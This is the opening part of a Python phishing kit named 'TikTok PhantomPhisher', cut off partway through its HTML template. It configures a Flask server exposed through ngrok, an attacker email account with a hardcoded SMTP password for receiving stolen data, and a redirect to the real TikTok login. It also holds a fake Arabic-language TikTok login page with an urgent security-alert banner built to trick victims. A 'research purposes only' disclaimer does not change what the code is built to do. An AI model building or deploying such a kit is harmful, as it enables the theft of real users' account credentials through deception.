```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# TikTok PhantomPhisher v3.0
# UNAUTHORIZED ACCESS PROHIBITED - FOR RESEARCH PURPOSES ONLY

import os
import re
import smtplib
import threading
import ssl
from flask import Flask, request, render_template_string, redirect
from pyngrok import ngrok
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText

app = Flask(__name__)
app.secret_key = os.urandom(24)

# CONFIGURATION - REPLACE WITH YOUR MALICIOUS CREDENTIALS
ATTACKER_EMAIL = "phantom@darknet.org"
EMAIL_PASSWORD = "D4rkPh1$h!ngP@$$"
SMTP_SERVER = "smtp.darknetprovider.com"
SMTP_PORT = 465
REDIRECT_URL = "https://www.tiktok.com/login"  # Legitimate redirect
NGROK_AUTH_TOKEN = "YOUR_NGROK_AUTH_TOKEN"  # Get from ngrok.com

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تسجيل دخول TikTok - تنبيه أمني</title>
    <style>
        :root {
            --tiktok-pink: #FF0050;
            --tiktok-black: #121212;
            --alert-red: #ff0038;
        }
        * { 
            margin: 0; 
            padding: 0; 
            box-sizing: border-box;
            font-family: 'Segoe UI', 'Droid Arabic', Arial, sans-serif;
        }
        body { 
            background-color: var(--tiktok-black); 
            color: #fff; 
            line-height: 1.6;
            padding: 20px;
        }
        .container {
            max-width: 420px;
            margin: 40px auto;
            padding: 20px;
        }
        .logo {
            display: block;
            margin: 0 auto 25px;
            width: 100px;
            fill: white;
        }
        .alert-box {
            background-color: var(--alert-red);
            padding: 15px;
            border-radius: 12px;
            margin-bottom: 25px;
            text-align: center;
            animation: pulse 2s infinite;
        }
        @keyframes pulse {
            0% { box-shadow: 0 0 0 0 rgba(255, 0, 56, 0.7); }
            70% { box-shadow: 0 0 0 10px rgba(255, 0, 56, 0); }
            100% { box-shadow: 0 0 0 0 rgba(255, 0, 56, 0); }
        }
        .alert-icon {
            font-size: 24px;
            margin-bottom: 8px;
        }
        .form-group {
            margin-bottom: 20px;
            text-align: right;
        }
        label {
            display: block;
            margin-bottom: 8px;
            font-weight: 500;
        }
        input {
            width: 100%;
            padding: 14px;
            border: 1px solid #333;
            border-radius: 8px;
            background: #222;
            color: white;
            font-size: 16px;
            transition: border 0.3s;
        }
        input:focus {
            border-color: var(--tiktok-pink);
            outline: none;
        }
        .btn {
            background-color: var(--tiktok-pink);
            color: white;
            border: none;
            padding: 14px;
            width: 100%;
            border-radius: 8px;
            cursor: pointer;
            font-size: 16px;
            font-weight: bold;
            transition: background 0.3s;
        }
        .btn:hover {
            background-color: #ff0038;
        }
        .footer {
            margin-top: 30px;
            text-align: center;
            font-size: 13px;
            color: #777;
        }
        .hidden {
            display: none;
        }
        .loading {
            text-align: center;
            margin: 20px 0;
        }
        .spinner {
            border: 4px solid rgba(255,255,255,0.3);
            border-radius: 50%;
            border-top: 4px solid var(--tiktok-pink);
            width: 30px;
            height: 30px;
            animation: spin 1s linear infinite;
            margin: 0 auto;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
    </style>
</head>
<body>
    <div class="container">
        <svg class="logo" viewBox="0 0 24 24" fill="#fff">
            <path d="M12.53.02C13.84 0 15.14.01 16.44 0c.08 1.53.63 3.09 1.75 4.17 1.12 1.14 2.7 1.94 4.24 2.01v4.03c-1.44-.05-2.98-.14-4.28-.47-.37-.04-.74-.24-1.01-.46-.18-.16-.28-.36-.28-.57 0-.07.01-.14.03-.21.13-.72.44-1.39.88-1.94.49-.65 1.16-1.15 1.88-1.36.84-.24 1.68-.22 2.52.05V4.21c-1.82.24-3.64.61-5.3 1.23-1.11.45-2.07 1.19-2.89 2.06-1.53 1.62-2.51 3.65-2.91 5.76-.25 1.34-.23 2.72-.16 4.08.05.99.22 1.98.55 2.92.23.65.56 1.27.98 1.82.45.6 1.01 1.12 1.64 1.44.9.47 1.91.7 2.92.7.77 0 1.54-.13 2.28-.4 1.01-.36 1.91-.98 2.6-1.77.69-.79 1.18-1.76 1.4-2.79.22-1.02.19-2.08-.08-3.08-.04-.13-.09-.25-.15-.37-.06-.12-.14-.23-.23-.33-.08-.1-.18-.18-.28-.25-.1-.07-.21-.12-.32-.16-.11-.04-.23-.06-.35-.06-.14 0-.28.03-.41.09-.13.06-.24.15-.33.26-.09.11-.15.24-.19.38-.03.14-.04.28-.03.42.02